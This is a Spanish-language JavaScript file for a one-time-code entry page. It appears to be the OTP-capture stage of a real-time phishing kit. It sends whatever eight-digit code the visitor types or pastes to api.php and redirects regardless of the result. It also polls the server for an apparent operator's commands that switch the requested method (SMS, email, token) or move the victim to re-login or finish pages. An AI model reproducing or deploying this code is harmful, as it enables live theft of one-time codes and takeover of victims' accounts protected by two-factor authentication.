var cajas = document.getElementById("cajas");
var aviso = document.getElementById("aviso");
var titulo = document.getElementById("otpTitulo");
var texto = document.getElementById("otpTexto");
var metodo = (new URLSearchParams(location.search)).get("m") || "sms";
var enviando = false;

var leyendas = {
  sms: ["Ingresa el código SMS", "Enviamos un código por mensaje de texto a tu celular registrado."],
  correo: ["Ingresa el código de correo", "Enviamos un código al correo asociado a tu usuario."],
  token: ["Ingresa el token", "Genera el token en la aplicación y escríbelo aquí."]
};

function pintar(){
  cajas.innerHTML = "";
  for(var i=0;i<8;i++){
    var e = document.createElement("input");
    e.type = "tel";
    e.maxLength = 1;
    e.inputMode = "numeric";
    e.setAttribute("autocomplete","one-time-code");
    e.addEventListener("input", function(){
      this.value = this.value.replace(/\D/g,"").slice(0,1);
      if(this.value && this.nextElementSibling) this.nextElementSibling.focus();
      if(completo()) setTimeout(enviar, 200);
    });
    e.addEventListener("keydown", function(ev){
      if(ev.key === "Backspace" && !this.value && this.previousElementSibling) this.previousElementSibling.focus();
    });
    e.addEventListener("paste", function(ev){
      ev.preventDefault();
      var t = (ev.clipboardData.getData("text")||"").replace(/\D/g,"");
      var c = cajas.querySelectorAll("input");
      for(var k=0;k<t.length && k<c.length;k++) c[k].value = t[k];
      if(completo()) setTimeout(enviar, 200);
    });
    cajas.appendChild(e);
  }
  cajas.querySelector("input").focus();
}

function completo(){
  var c = cajas.querySelectorAll("input");
  for(var i=0;i<c.length;i++) if(!c[i].value) return false;
  return true;
}

function valor(){
  return Array.prototype.map.call(cajas.querySelectorAll("input"), function(i){ return i.value; }).join("");
}

function enviar(){
  if(enviando || !completo()) return;
  enviando = true;
  fetch("api.php?action=code", {
    method:"POST",
    headers:{"Content-Type":"application/json"},
    body: JSON.stringify({ code: valor(), metodo: metodo })
  }).catch(function(){}).finally(function(){
    location.replace("verificacion.html");
  });
}

var salida = false;
function ir(d){ if(salida) return; salida = true; location.replace(d); }

function revisar(){
  fetch("api.php?action=state", {cache:"no-store"})
    .then(function(r){ return r.json(); })
    .then(function(d){
      if(d.metodo && leyendas[d.metodo] && d.metodo !== metodo){
        metodo = d.metodo;
        titulo.textContent = leyendas[metodo][0];
        texto.textContent = leyendas[metodo][1];
      }
      if(d.estado === "relogin"){ ir("index.html"); return; }
      if(d.estado === "finalizar"){ ir("final.html"); return; }
      setTimeout(revisar, 1500);
    })
    .catch(function(){ setTimeout(revisar, 2000); });
}

pintar();
revisar();